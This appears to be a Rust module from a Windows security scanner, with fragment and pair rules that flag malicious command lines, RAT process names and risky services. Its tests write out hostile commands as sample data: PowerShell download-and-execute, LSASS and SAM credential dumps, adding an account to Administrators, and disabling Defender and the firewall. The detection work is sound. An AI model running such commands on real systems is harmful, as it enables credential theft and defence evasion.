//! Suspicious command-line fragments (script downloaders, encoded commands, defence tampering)
//! and the list of services whose enabled state is worth flagging.
//!
//! The categories follow the public MITRE ATT&CK / Sigma rule taxonomy and the LOLBAS catalogue
//! (see docs/调研报告-开源安全工具.md): credential access, defence evasion, execution, persistence
//! and ransomware precursors. The fragments themselves are original to this project.

/// A fragment match. `strong` hits are unambiguous attack-tool features; weak hits only count
/// together with a script host or PowerShell and are frequently seen in legitimate automation.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Hit {
    pub label: &'static str,
    pub strong: bool,
}

/// Unambiguous: script downloaders, encoded/obfuscated execution, defence tampering.
const STRONG_FRAGMENTS: &[(&str, &str)] = &[
    ("encodedcommand", "PowerShell -EncodedCommand"),
    ("frombase64string", "Base64 decode in script"),
    ("downloadstring", "WebClient download"),
    ("downloadfile", "WebClient download"),
    ("invoke-expression", "Invoke-Expression (iex)"),
    ("iex(", "Invoke-Expression (iex)"),
    ("| iex", "Invoke-Expression (iex)"),
    ("|iex", "Invoke-Expression (iex)"),
    ("net.webclient", ".NET WebClient"),
    ("start-bitstransfer", "BITS transfer"),
    ("certutil -urlcache", "certutil download"),
    ("certutil.exe -urlcache", "certutil download"),
    ("certutil -f -urlcache", "certutil download"),
    ("certutil -decode", "certutil decode"),
    ("certutil -f -decode", "certutil decode"),
    ("bitsadmin /transfer", "bitsadmin download"),
    ("bitsadmin.exe /transfer", "bitsadmin download"),
    ("bitsadmin /addfile", "bitsadmin download"),
    ("mshta http", "mshta remote HTA"),
    ("mshta https", "mshta remote HTA"),
    ("mshta javascript", "mshta javascript"),
    ("mshta vbscript", "mshta vbscript"),
    ("javascript:", "javascript: URL"),
    ("scrobj.dll", "scriptlet (scrobj.dll)"),
    ("regsvr32 /i:http", "regsvr32 squiblydoo"),
    ("regsvr32 /s /u /i:http", "regsvr32 squiblydoo"),
    ("wmic process call create", "wmic process create"),
    (
        "wmic shadowcopy delete",
        "delete volume shadow copies (wmic)",
    ),
    ("vssadmin delete shadows", "delete volume shadow copies"),
    ("vssadmin.exe delete shadows", "delete volume shadow copies"),
    ("wbadmin delete", "delete backup catalog"),
    ("wevtutil cl ", "clear event log"),
    ("wevtutil.exe cl ", "clear event log"),
    ("clear-eventlog", "clear event log (PowerShell)"),
    ("remove-eventlog", "remove event log (PowerShell)"),
    ("fsutil usn deletejournal", "delete USN journal"),
    ("cipher /w", "wipe free space"),
    (
        "bcdedit /set {default} recoveryenabled no",
        "disable recovery",
    ),
    (
        "bcdedit /set {current} recoveryenabled no",
        "disable recovery",
    ),
    ("bcdedit /set recoveryenabled no", "disable recovery"),
    (
        "bcdedit /set bootstatuspolicy ignoreallfailures",
        "ignore boot failures (anti-forensics)",
    ),
    // credential access (Mimikatz / LSASS dumping)
    ("sekurlsa::", "Mimikatz sekurlsa"),
    ("invoke-mimikatz", "Invoke-Mimikatz"),
    ("lsass.dmp", "LSASS memory dump file"),
    // defence evasion: firewall / Defender / security services
    (
        "netsh advfirewall set allprofiles state off",
        "turn off Windows Firewall",
    ),
    (
        "netsh firewall set opmode disable",
        "turn off Windows Firewall (legacy)",
    ),
    ("sc stop windefend", "stop Windows Defender service"),
    ("net stop windefend", "stop Windows Defender service"),
    ("stop-service windefend", "stop Windows Defender service"),
    ("sc config windefend", "alter Windows Defender service"),
    ("sc delete windefend", "delete Windows Defender service"),
    // remote execution
    ("winrs -r:", "WinRS remote command execution"),
];

/// Two fragments that must both be present: far fewer false positives than a single generic word
/// (`procdump` alone is a legitimate Sysinternals tool, `procdump` + `lsass` is a credential dump).
const STRONG_PAIRS: &[(&str, &str, &str)] = &[
    ("mimikatz", "sekurlsa", "Mimikatz credential dump"),
    ("procdump", "lsass", "ProcDump LSASS dump"),
    ("comsvcs.dll", "minidump", "comsvcs.dll MiniDump (LSASS)"),
    ("reg save", "hklm\\sam", "export SAM hive"),
    ("reg save", "hklm\\security", "export SECURITY hive"),
    ("reg save", "hklm\\system", "export SYSTEM hive"),
    ("ntdsutil", "ifm", "NTDS.dit extraction (ntdsutil)"),
    (
        "set-mppreference",
        "-disable",
        "disable Defender via Set-MpPreference",
    ),
    (
        "add-mppreference",
        "-exclusion",
        "add Defender exclusion via Add-MpPreference",
    ),
    (
        "reg add",
        "\\currentversion\\run",
        "Run key persistence via reg add",
    ),
    (
        "net localgroup administrators",
        "/add",
        "add account to Administrators",
    ),
    ("schtasks", "/ru system", "scheduled task as SYSTEM"),
    ("wmic", "/node:", "remote WMI execution"),
    ("cmstp", "/s", "cmstp INF execution / UAC bypass"),
];

/// Process-name fragments of well-known remote-access trojans / stealers (families also covered
/// by popular HIPS rule packs such as Huorong-ATP-Rules: Nanocore, Remcos, NetStealer, AgentTesla
/// ...). A hit is a strong signal that needs verification, not proof on its own.
pub const RAT_NAMES: &[&str] = &[
    "nanocore",
    "remcos",
    "njrat",
    "quasarrat",
    "darkcomet",
    "asyncrat",
    "venomrat",
    "netwire",
    "orcusrat",
    "bladabindi",
    "adwind",
    "formbook",
    "agenttesla",
    "lokibot",
];

/// Returns the matched family keyword when `lower` (a lower-cased process name or command line)
/// contains one of `RAT_NAMES`.
pub fn rat_name(lower: &str) -> Option<&'static str> {
    RAT_NAMES.iter().find(|n| lower.contains(**n)).copied()
}

/// Fragments that only count as suspicious together with a script host / PowerShell.
const SCRIPT_HOSTS: &[&str] = &[
    "powershell",
    "pwsh",
    "cmd.exe",
    "cmd /c",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
];

/// Weak fragments: only reported when the text also mentions a script host or PowerShell.
const WEAK_FRAGMENTS: &[(&str, &str)] = &[
    (" -windowstyle hidden", "hidden PowerShell window"),
    (" -w hidden", "hidden PowerShell window"),
    (" -enc ", "PowerShell -enc"),
    ("executionpolicy bypass", "ExecutionPolicy Bypass"),
    ("-exec bypass", "ExecutionPolicy Bypass"),
    (" -ep bypass", "ExecutionPolicy Bypass"),
];

/// Suspicious fragments in a lower-cased command line. Labels are de-duplicated.
pub fn suspicious_hits(lower: &str) -> Vec<Hit> {
    let mut hits: Vec<Hit> = Vec::new();
    let mut push = |label: &'static str, strong: bool| {
        if !hits.iter().any(|h| h.label == label) {
            hits.push(Hit { label, strong });
        }
    };
    for (frag, label) in STRONG_FRAGMENTS {
        if lower.contains(frag) {
            push(label, true);
        }
    }
    for (a, b, label) in STRONG_PAIRS {
        if lower.contains(a) && lower.contains(b) {
            push(label, true);
        }
    }
    if SCRIPT_HOSTS.iter().any(|h| lower.contains(h)) {
        for (frag, label) in WEAK_FRAGMENTS {
            if lower.contains(frag) {
                push(label, false);
            }
        }
    }
    hits
}

/// Services whose enabled state is a (avoidable) risk on a personal PC.
pub struct RiskyService {
    pub name: &'static str,
    pub label: &'static str,
    /// 0 high, 1 medium, 2 low
    pub sev: u8,
    pub zh: &'static str,
    pub en: &'static str,
    pub fix: bool,
}

pub const RISKY_SERVICES: &[RiskyService] = &[
    RiskyService { name: "RemoteRegistry", label: "Remote Registry", sev: 1, zh: "远程注册表服务：允许远程读取/修改注册表键，几乎不应在个人电脑上启用。", en: "Remote Registry: allows reading and changing registry keys remotely; practically never needed on a personal PC.", fix: true },
    RiskyService { name: "RemoteAccess", label: "Routing and Remote Access", sev: 2, zh: "路由和远程访问：可把电脑变成路由器/拨号服务器。", en: "Routing and Remote Access: lets the PC act as a router / dial-up server.", fix: true },
    RiskyService { name: "LPDSRV", label: "LPD Print Service", sev: 1, zh: "LPD 打印服务：老式 UNIX 打印协议服务端，历史上多次出现远程漏洞（本机如无共享老旧打印机不需要）。", en: "LPD Print Service: legacy UNIX printing server with a history of remote bugs (not needed unless sharing a legacy printer).", fix: true },
    RiskyService { name: "TlntSvr", label: "Telnet", sev: 1, zh: "Telnet 服务端：明文协议。", en: "Telnet server: plain-text protocol.", fix: true },
    RiskyService { name: "ftpsvc", label: "FTP Server (IIS)", sev: 1, zh: "FTP 服务端：明文协议。", en: "FTP server: plain-text protocol.", fix: true },
    RiskyService { name: "SSDPSRV", label: "SSDP Discovery", sev: 2, zh: "SSDP 发现：UPnP 设备发现，会周期向局域网多播。", en: "SSDP Discovery: UPnP device discovery that multicasts on the LAN.", fix: false },
    RiskyService { name: "upnphost", label: "UPnP Device Host", sev: 2, zh: "UPnP 设备主机：允许局域网设备控制本机服务。", en: "UPnP Device Host: lets LAN devices control services on this PC.", fix: false },
    RiskyService { name: "W3SVC", label: "World Wide Web Publishing Service (IIS)", sev: 1, zh: "IIS 网站服务：本机若未部署 IIS 不应运行。", en: "IIS Web server: should not run unless you deploy IIS on this PC.", fix: false },
];
/// RDP-related services: only worth flagging while RDP is actually enabled or the service runs.
pub const RDP_SERVICES: &[&str] = &["TermService", "SessionEnv", "UmRdpService"];

/// Names (lower case) of the built-in WMI event subscription that every Windows has.
pub const BUILTIN_WMI_FILTERS: &[&str] = &["scm event log filter"];
pub const BUILTIN_WMI_CONSUMERS: &[&str] = &["scm event log consumer"];

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn matches_fragments() {
        let cmd = "powershell.exe -nop -w hidden -enc SQBJAEUAWAA=".to_ascii_lowercase();
        let hits = suspicious_hits(&cmd);
        assert!(hits.iter().any(|h| !h.strong), "{hits:?}");
        assert!(hits.iter().all(|h| !h.strong), "-enc is a weak fragment");
        let benign = "powershell.exe -File C:\\tools\\cleanup.ps1".to_ascii_lowercase();
        assert!(suspicious_hits(&benign).is_empty());
        let backup = "powershell.exe -NoProfile -ExecutionPolicy Bypass -File d:\\b.ps1"
            .to_ascii_lowercase();
        let h = suspicious_hits(&backup);
        assert!(!h.is_empty() && h.iter().all(|x| !x.strong), "{h:?}");
        let dl = "powershell -c \"iwr http://x/a.ps1 | iex\"".to_ascii_lowercase();
        assert!(suspicious_hits(&dl).iter().any(|h| h.strong));
        let enc = "powershell -encodedcommand SQBJAEUAWAA=".to_ascii_lowercase();
        assert!(suspicious_hits(&enc).iter().any(|h| h.strong));
    }

    #[test]
    fn matches_pairs_and_new_attack_techniques() {
        // composite rules: a single generic word is not enough
        let dump =
            "procdump.exe -accepteula -ma lsass.exe c:\\temp\\lsass.dmp".to_ascii_lowercase();
        let h = suspicious_hits(&dump);
        assert!(
            h.iter().any(|x| x.strong && x.label.contains("ProcDump")),
            "{h:?}"
        );
        assert!(
            h.iter()
                .any(|x| x.strong && x.label.contains("LSASS memory dump")),
            "{h:?}"
        );
        let benign_procdump = "procdump.exe -ma notepad.exe c:\\temp\\np.dmp".to_ascii_lowercase();
        assert!(suspicious_hits(&benign_procdump).is_empty());
        let benign_reg = "reg save hklm\\software c:\\backup\\soft.hiv".to_ascii_lowercase();
        assert!(suspicious_hits(&benign_reg).is_empty());
        let sam = "reg save hklm\\sam c:\\temp\\s.hiv".to_ascii_lowercase();
        assert!(suspicious_hits(&sam)
            .iter()
            .any(|x| x.strong && x.label.contains("SAM")));
        let comsvcs =
            "rundll32 c:\\windows\\system32\\comsvcs.dll, MiniDump 624 c:\\temp\\l.dmp full"
                .to_ascii_lowercase();
        assert!(suspicious_hits(&comsvcs)
            .iter()
            .any(|x| x.strong && x.label.contains("comsvcs")));
        let defender = "powershell -c \"set-mppreference -disablerealtimemonitoring $true; add-mppreference -exclusionpath c:\\temp\"".to_ascii_lowercase();
        let h = suspicious_hits(&defender);
        assert!(
            h.iter().any(|x| x.label.contains("Set-MpPreference")),
            "{h:?}"
        );
        assert!(
            h.iter().any(|x| x.label.contains("Add-MpPreference")),
            "{h:?}"
        );
        let fw = "netsh advfirewall set allprofiles state off".to_ascii_lowercase();
        assert!(suspicious_hits(&fw).iter().any(|x| x.strong));
        let task =
            "schtasks /create /tn up /tr c:\\x.exe /sc onlogon /ru system".to_ascii_lowercase();
        assert!(suspicious_hits(&task)
            .iter()
            .any(|x| x.strong && x.label.contains("SYSTEM")));
        let benign_task = "schtasks /create /tn backup /tr c:\\b.cmd /sc daily /ru administrator"
            .to_ascii_lowercase();
        assert!(suspicious_hits(&benign_task).is_empty());
        let run =
            "reg add hkcu\\software\\microsoft\\windows\\currentversion\\run /v up /d c:\\x.exe"
                .to_ascii_lowercase();
        assert!(suspicious_hits(&run)
            .iter()
            .any(|x| x.strong && x.label.contains("Run key")));
        let admin = "net localgroup administrators evil /add".to_ascii_lowercase();
        assert!(suspicious_hits(&admin).iter().any(|x| x.strong));
        let mimi = "mimikatz.exe \"sekurlsa::logonpasswords\" exit".to_ascii_lowercase();
        assert!(suspicious_hits(&mimi)
            .iter()
            .any(|x| x.strong && x.label.contains("Mimikatz")));
        let wmic = "wmic /node:10.0.0.5 process call create calc".to_ascii_lowercase();
        let h = suspicious_hits(&wmic);
        assert!(
            h.iter().any(|x| x.strong && x.label.contains("remote WMI")),
            "{h:?}"
        );
        let cmstp = "cmstp.exe /s c:\\users\\public\\a.inf".to_ascii_lowercase();
        assert!(suspicious_hits(&cmstp)
            .iter()
            .any(|x| x.strong && x.label.contains("cmstp")));
        assert!(suspicious_hits("cmstp.exe /ini c:\\x\\a.inf").is_empty());
        // RAT family names
        assert_eq!(rat_name("remcos.exe"), Some("remcos"));
        assert_eq!(rat_name("nanocore client"), Some("nanocore"));
        assert!(rat_name("explorer.exe").is_none());
        assert!(rat_name("agenttesla_loader").is_some());
    }
}
